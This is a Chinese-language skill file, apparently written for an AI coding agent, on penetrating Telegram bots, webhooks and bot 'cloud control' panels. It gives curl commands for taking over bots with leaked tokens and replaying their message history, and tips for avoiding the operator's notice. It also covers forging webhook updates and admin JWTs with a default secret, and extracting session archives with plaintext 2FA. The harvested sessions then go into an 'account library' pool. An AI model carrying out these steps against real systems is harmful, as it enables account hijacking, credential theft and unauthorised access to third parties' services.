| PyInstaller bot/RAT | pyinstxtractor 解包 → 反编译 .pyc → grep token/chat_id/命令处理(案例:NursultanClient) |
| 前端 JS(drainer/stealer) | 先搜 api.telegram.org/token/chat_id 字符串锚点 → 沿调用回推;重度混淆用 de4js/AST 还原;注意假私钥诱饵 |
| APK(混合 bot 客户端) | jadx 解包 → token/后端 URL;后端在服务端则转 web 渗透 |
| 开源 bot 源码 | pip-audit / npm audit 审计依赖(aiogram<3.22 WebApp 签名 `==` 时序洞、pyTelegramBotAPI→aiohttp CVE-2024-23334 等) |

## 第 5 步: 情报聚类与归属(恶意 bot)

- 同 token / 同 webhook URL / 同描述文本 / 同 chat_id → 同一运营者
- webhook 基础设施是 pivot:webhook.site / *.pipedream.net / *.trycloudflare.com / livegram.io = 一次性中继;自有域名 = 运营者基建
- bot 自曝:`getMyDescription`、menu web-app URL(→ Mini App 攻击面)、pinned message 常带广告或误泄 token
- 工具:matkap(0x6rss/matkap)——token 验证/Hunt 前转/IOC Discovery(ThreatFox/urlscan/ZoomEye)/统计面板

## 关联
- 完整资料汇编:`D:\渗透\TGbot渗透逆向资料\TGbot渗透逆向_资料汇编.md`(含 30+ 案例全文链接、writeups 过滤文件、防御速查)
- 相关技能:tg-bot-backend-pentest(后台面板)、telegram-webapp-api-pentest(Mini App initData)、tg-bot-operations(自营 bot)、bot-panel-spacemapping(测绘)

---

<!-- 补充视角: tg-bot-token-webhook-fullchain (兄弟技能库 2026-09-12) -->

---
name: tg-bot-token-webhook-fullchain
description: "TG bot token/webhook渗透时使用。触发: bot token接管, setWebhook, 云控面板。"
version: 1.0.0
license: MIT
metadata:
    related_skills: [tg-bot-pentest-reverse, tg-walletbot-pentest, tg-webapp-pentest, tg-bot-live-pentest, surveyengine-knowledge-pack]
---

# TG Bot Token/Webhook/云控面板 全链渗透

## When to Use

遇到正文顶部触发指纹/关键词时使用本技能(吸收自测绘引擎知识包)。完整卡全文: 镜像 `D:\博彩通杀\技能库\测绘引擎知识包\.cursor\skills\<原名>\SKILL.md`。


来源: 测绘引擎知识包吸收。5 面攻击面(A token / B webhook / C 业务逻辑 / D 生态 / E 客户端源码)。完整卡: 镜像 `.cursor\skills\tg-bot-webhook-hijack\SKILL.md` + `tg-cloud-panel\SKILL.md`。

## A 面: Token 泄露 → 全接管(最高频)
```bash
# Token 格式: <bot_id>:<35位secret>;grep 正则
grep -oE '[0-9]{10}:[A-Za-z0-9_-]{35}'
# 验证 + 回放历史
curl -s "https://api.telegram.org/bot${TOKEN}/getMe"
curl -s "https://api.telegram.org/bot${TOKEN}/getUpdates?offset=-1000"
# 先 getWebhookInfo(有 webhook=bot 在跑,动静大)再决定截流或只 forwardMessage
curl -s "https://api.telegram.org/bot${TOKEN}/getWebhookInfo"
```

| 泄露途径 | 打法 |
|---|---|
| 前端 JS 硬编码 | `curl -s https://target/_nuxt/*.js \| grep -oE '[0-9]{10}:[A-Za-z0-9_-]{35}'` |
| GitHub/历史 | `gitleaks detect` / `trufflehog git`(规则 `[0-9]{10}:...35`) |
| .env/docker-compose | `/.env`、`/docker-compose.yml` 目录爆破 `BOT_TOKEN=` |
| 钓鱼 kit | open dir 挖 `sign/*.html` 每变体轮换自己的 token |
| 日志 | laravel.log/app.log 搜 token 正则 |

**拿到 token 别立刻 getUpdates 拉全量**(运营者可能监控);先 getWebhookInfo 评估。

## B 面: Webhook 后端攻击
- 签名缺失确认 → 伪造 update 执行命令;**伪造 admin from.id 提权**
- secret_token 缺失 = L1;伪造 update 执行命令 = L2;伪造 admin 提权 = L3;Stars 支付伪造白嫖 = L3
- 断原通知流操作(set-webhook 到自己 URL)**先问**或用测试 bot

## C 面: 云控面板认族(四族,禁止混打)
| 指纹 | 走 | 不要做 |
|---|---|---|
| `gAAAAA` / `:8000/:8020` / Fernet | Fernet session 解密(本族) | 当 JWT 弱钥结案 |
| 「系统选择」`/tgcloud_pc` `/customer` / OSS STS | tg-cloud-control 扩展(双应用) | 打 Fernet/proxy |
| JWT HS256 `your_secret_key` / `/proxy/list` / `/admin/users` / Session ZIP | **伪造 admin → GET /proxy/list /admin/users → Session ZIP 收明文 2FA** | 打 Fernet/OSS |
| `/main.wasm` + `window.goEncrypt` + 掩码票 | 有头浏览器 oracle + jwt probe | 先逆向 WASM |

- **JWT 第三族顺序**: 手工试 `your_secret_key` → 伪造 admin → `/proxy/list` `/admin/users` 未授权读 → Session ZIP 明文 2FA → 撤权后枚举 `ver/version/v/jti`(五次内复活才报)
- **成功口径 = 可登录 session**,不是手机号/代理条数

## 云控平台(系统选择双应用)
- 架构: `/tgcloud_pc`(用户后台)+ `/customer`(客服系统);PHP 后端(index.php/.php 全 403);9000 端口 Swoole WS(HTTP 直连 400)
- `/api/common/config_init` 未授权 200 → 泄露 platform_name/websocket_url/cdn_url/auths/价格
- FOFA `domain="<目标>"` → 同平台多节点(不同 IP 同「系统选择」页同 OSS bucket)

## 下游衔接
- Fernet 族 → 解 session key;`:3000` Vite → vite-fs-read;明文 session 外连验活
- Bot 管理面越权 → 本卡 A/B 面;FastAdmin Shop `/shop_hq` → fastadmin 专卡
- 解出明文 session 入池 → tg-account-library

## 完整情报
镜像 `D:\博彩通杀\技能库\测绘引擎知识包\.cursor\skills\tg-bot-webhook-hijack\SKILL.md`(417行全链)
